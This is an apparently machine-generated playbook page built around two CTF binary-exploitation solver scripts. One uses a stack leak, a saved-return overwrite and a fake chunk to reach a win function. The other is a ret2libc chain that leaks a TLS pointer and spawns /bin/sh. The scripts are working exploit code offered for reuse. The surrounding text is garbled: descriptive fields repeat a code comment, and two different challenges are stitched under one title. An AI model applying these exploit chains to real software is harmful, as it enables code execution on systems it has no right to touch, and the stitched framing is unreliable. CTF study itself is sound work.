# Solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4BAB88537F0A8052`
> Repository: 0xL4ugh/0xL4ugh-CTF-V5-public
> Original path: pwn/House-of-Pain/Solver/solve.py
> Source: https://github.com/0xL4ugh/0xL4ugh-CTF-V5-public/blob/4d960bc7355ed178b1949bdfffcc9cbd8f65ea55/pwn/House-of-Pain/Solver/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 0 XL 4 Ugh CTF V 5 Public
**Difficulty:** 

## Description

!/usr/bin/env python3 # good luck pwning :) # Leak stack address exploiting unterminated buffer in small_read

## Concept

!/usr/bin/env python3 # good luck pwning :) # Leak stack address exploiting unterminated buffer in small_read

## Objective

Use the documented Solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Solver
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 # good luck pwning :) # Leak stack address exploiting unterminated buffer in small_read

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Solver

Run the documented Solver script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched")

context.binary = exe
context.terminal = ['tmux', 'splitw', '-h']
context.arch = "amd64" # Change this for different arch
context.log_level = "info"

def conn():
    if args.REMOTE:
        r = remote("127.0.0.1", 1337)
    else:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)

    return r

def main():
    r = conn()

    # good luck pwning :)

    # Leak stack address exploiting unterminated buffer in small_read
    r.sendline(str(1))
    r.sendlineafter(b'Enter size: \n', str(0x20))
    r.sendafter(b'Enter your message: \n', b'A' * 0x18)
    r.recvn(0x18)
    stack_leak = u64(r.recvline().strip().ljust(0x8, b'\x00'))
    log.success(f"Stack leak: {hex(stack_leak)}")

    # CHOP
    r.sendline(str(1))
    r.sendlineafter(b'Enter size: \n', str(0x20))
    
    big_read_rbp_addr = stack_leak + 0x10
    small_read_saved_rbp = stack_leak + 0x30

    payload = flat(
        b"A" * 0x30,
        small_read_saved_rbp, # small_read rbp
        0x4016a1 + 0x1, # small_read return addres -> big_read inside try block
        b'B' * 0x10,
        big_read_rbp_addr, # value to be freed by big_buffer destructor in big_read cleanup handler
        0x40,   # fake chunk size
        b'C' * 0x20,
        exe.bss(), # big_read saved rbp
        0x401397 + 0x1 # big_read return address -> main inside try block
    )
    r.sendafter(b'Enter your message: \n', payload)

    r.sendline(str(1))
    r.sendlineafter(b'Enter size: \n', str(0x30))
    win_addr = 0x401773
    payload = flat(
        b'A' * 8, # rbp
        win_addr
    )
    r.sendafter(b'Enter your message: \n', payload)

    r.interactive()

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python3 # good luck pwning :)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Solver

Run the documented Solver script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.terminal = ['tmux', 'splitw', '-h']
context.arch = "amd64" # Change this for different arch
context.log_level = "info"

def conn():
    if args.REMOTE:
        r = remote("127.0.0.1", 1337)
    else:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)

    return r

def main():
    r = conn()

    # good luck pwning :)

    payload = flat(
        b"A" * 0x28,
        exe.sym["gets"],
        exe.sym["gets"],
        exe.sym["puts"],
        exe.sym["main"],
    )

    r.sendlineafter(b"Can you get me?\n", payload)

    payload = flat(
        p32(0x0),  # lock
        b"A" * 0x4,  # cnt
        b'B' * 0x8 # owner
    ) 
    r.sendline(payload)
    r.sendline(b"CCCC")

    r.recvn(8)
    tls = u64(r.recvline().strip().ljust(8, b'\x00'))
    log.success(f"tls: {hex(tls)}")

    # ret2libc
    libc.address = tls + 0x28c0
    log.success(f"libc base: {hex(libc.address)}")

    payload = flat(
        b"A" * 0x20,
        exe.bss(),
        exe.sym['gets'],
        libc.sym['system']
    )
    r.sendlineafter(b"Can you get me?\n", payload)

    r.sendline(b"/bin" + p8(u8(b"/")+1) + b"sh")

    r.interactive()

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `0xL4ugh/0xL4ugh-CTF-V5-public`
- Path: `pwn/House-of-Pain/Solver/solve.py`
- Commit: `4d960bc7355ed178b1949bdfffcc9cbd8f65ea55`
- URL: https://github.com/0xL4ugh/0xL4ugh-CTF-V5-public/blob/4d960bc7355ed178b1949bdfffcc9cbd8f65ea55/pwn/House-of-Pain/Solver/solve.py
- Source: https://github.com/0xL4ugh/0xL4ugh-CTF-V5-public/blob/4d960bc7355ed178b1949bdfffcc9cbd8f65ea55/pwn/No-One-Gets-Me/Solver/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
